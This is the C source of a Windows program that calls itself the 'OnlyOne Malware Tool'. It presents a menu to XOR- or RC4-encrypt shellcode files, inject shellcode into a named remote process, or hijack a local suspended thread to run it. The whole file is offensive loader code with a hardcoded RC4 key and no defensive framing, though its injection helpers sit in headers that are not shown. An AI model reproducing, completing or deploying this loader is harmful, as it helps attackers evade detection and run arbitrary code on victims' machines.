#include <Windows.h>
#include <stdio.h>
#include "utils.h"
#include "obfuscation.h"
#include <time.h>
#include "Inject.h"

#pragma warning(disable:4996)

int main() {

	int option = 0;
	srand((unsigned int)time(NULL));


	printf("========================================================\n");
	printf("\t[*] Welcome to OnlyOne Malware Tool [*]\n");
	printf("========================================================\n");
	printf("\tYou Have several options to choise\n");
	printf("[1] Encrypted Shellcode in XOR, RC4, UUID \n");
	printf("[2] Process Injection \n");
	printf("[3] Thread Hijacking Local Thread Creation \n");
	scanf("%d", &option);

	switch (option) {
	case 1: {
		int Method = 0;
		printf("What type of encryption do you choose? \n");
		printf("[1] XOR \n");
		printf("[2] RC4 \n");
		scanf("%d", &Method);

		switch (Method) {
		case 1: {
			char fileInput[MAX_PATH] = { 0 };
			unsigned char* pPayloadData = NULL;
			DWORD sPayloadSize = 0;
			BYTE key = 0;
			int printoption = 0;

			printf("[*] Enter the file .bin for encryption: \n");
			scanf("%s", fileInput);

			ReadRawFile(fileInput, &sPayloadSize, &pPayloadData);
			GenerateRandomBytes(&key, 1);

			printf("[+] Generated key: 0x%02X\n", key);
			Xor_Encrypted(pPayloadData, sPayloadSize, key);


			printf("[*] You Need that print the encrypted payload?\n");
			printf("[1] YES\n");
			printf("[2] No\n");
			scanf("%d", &printoption);
			if (printoption != 2) {
				PrintHexBytes("Shellcode", pPayloadData, sPayloadSize);
			}


			HeapFree(GetProcessHeap(), 0, pPayloadData);
			break;
		}
		case 2: {
			char FileInput[MAX_PATH] = { 0 };
			unsigned char* pPayload = NULL;
			DWORD sPayload = 0;
			unsigned char Rc4Key[] = { 0x6F, 0x6E, 0x6C, 0x79, 0x6F, 0x6E, 0x65, 0x69, 0x6E, 0x6A, 0x65, 0x63, 0x74, 0x01, 0x00, 0x05};
			int printoption = 0;

			printf("[*] Enter the file .bin for encryption: \n");
			scanf("%s", FileInput);
			ReadRawFile(FileInput, &sPayload, &pPayload);
			Rc4Function(Rc4Key, pPayload, sizeof(Rc4Key), sizeof(pPayload));

			printf("[*] You Need that print the encrypted payload?\n");
			printf("[1] YES\n");
			printf("[2] No\n");
			scanf("%d", &printoption);
			if (printoption != 2) {
				PrintHexBytes("Shellcode", pPayload, sPayload);
			}

			HeapFree(GetProcessHeap(), 0, pPayload);
			break;
		}
		}
		break;
	}
	case 2: {
		unsigned char* pPayload = NULL;
		char process[MAX_PATH] = { 0 };
		char FileInput[MAX_PATH] = { 0 };
		unsigned char Rc4Key[] = { 0x6F, 0x6E, 0x6C, 0x79, 0x6F, 0x6E, 0x65, 0x69, 0x6E, 0x6A, 0x65, 0x63, 0x74, 0x01, 0x00, 0x05 };
		DWORD sPayload = 0;
		BYTE key = 0;
		DWORD pPID = 0;
		HANDLE hPROCESS = NULL;
		int encrypt = 0;

		printf("[*] You choice -> Process Injection [*]\n");
		printf("[*] Enter The Process Name for Injection: \n");
		scanf("%s", process);
		EnumerateProcess(process,&pPID,&hPROCESS);
		printf("Process Found: %s, ProcessID: %d \n", process, pPID);
		
		printf("[+] Enter file name .bin to Shellcode: ");
		scanf("%s", FileInput);
		ReadRawFile(FileInput, &sPayload, &pPayload);

		printf("You need encrypt Shellcode, Select 1: [1]RC4 or [2]XOR? \n");
		scanf("%d", &encrypt);
		if (encrypt == 1) {
			Rc4Function(Rc4Key, pPayload, sizeof(Rc4Key), sizeof(pPayload));
		}
		else{
			GenerateRandomBytes(&key, 1);
			printf("[+] Generated key: 0x%02X\n", key);
			Xor_Encrypted(pPayload, sPayload, key);
			PrintHexBytes("Shellcode", pPayload, sPayload);
		}

		printf("[!] Ready to Remote Process Injection -> PRESS <ENTER> <-[!] \n");
		getchar();

		if (encrypt == 1) {
			Rc4Function(Rc4Key, pPayload, sizeof(Rc4Key), sizeof(pPayload));
		}
		else {
			Xor_Encrypted(pPayload, sPayload, key);
		}

		Inject(&hPROCESS,pPayload,sPayload);
		printf("Shellcode Execute Successfully inside to memory Remote Process [%s] - PID: [%d]\n", process, pPID);

		HeapFree(GetProcessHeap(), 0, pPayload);
		CloseHandle(hPROCESS);
		break;
	}
	case 3: {
		unsigned char* pPayload = NULL;
		char FileInput[MAX_PATH] = { 0 };
		unsigned char Rc4Key[] = { 0x6F, 0x6E, 0x6C, 0x79, 0x6F, 0x6E, 0x65, 0x69, 0x6E, 0x6A, 0x65, 0x63, 0x74, 0x01, 0x00, 0x05 };
		DWORD sPayload = 0;
		BYTE key = 0;
		int encrypt = 0;

		printf("[*] You Choise THREAD HIJACKING LOCAL [*] \n");
		printf("[+] Enter file name .bin to Shellcode: ");
		scanf("%s", FileInput);
		ReadRawFile(FileInput, &sPayload, &pPayload);
		printf("You need encrypt Shellcode, Select 1: [1]RC4 or [2]XOR? \n");
		scanf("%d", &encrypt);
		if (encrypt == 1) {
			Rc4Function(Rc4Key, pPayload, sizeof(Rc4Key), sizeof(pPayload));
		}
		else {
			GenerateRandomBytes(&key, 1);
			printf("[+] Generated key: 0x%02X\n", key);
			Xor_Encrypted(pPayload, sPayload, key);
			PrintHexBytes("Shellcode", pPayload, sPayload);
		}

		printf("[!] Ready to Thread Hijack [!] \n");
		printf("[+] Loading.......[+] \n");
		printf("[*] Press Enter to Continue [*]\n");
		getchar();
		if (encrypt == 1) {
			Rc4Function(Rc4Key, pPayload, sizeof(Rc4Key), sizeof(pPayload));
		}
		else {
			Xor_Encrypted(pPayload, sPayload, key);
		}

		HANDLE hThread = NULL;
		hThread = CreateThread(NULL, NULL, (LPTHREAD_START_ROUTINE)&FunctionSacrificie, NULL, CREATE_SUSPENDED, NULL);
		ThreadHijacking(pPayload, sPayload, &hThread);

		ResumeThread(hThread);
		WaitForSingleObject(hThread, INFINITE);
		CloseHandle(hThread);
		HeapFree(GetProcessHeap(), 0, pPayload);
		break;
	}

	}

	printf("\n[*] Press any key to exit...\n");
	getchar();
	getchar(); 

	return 0;
}
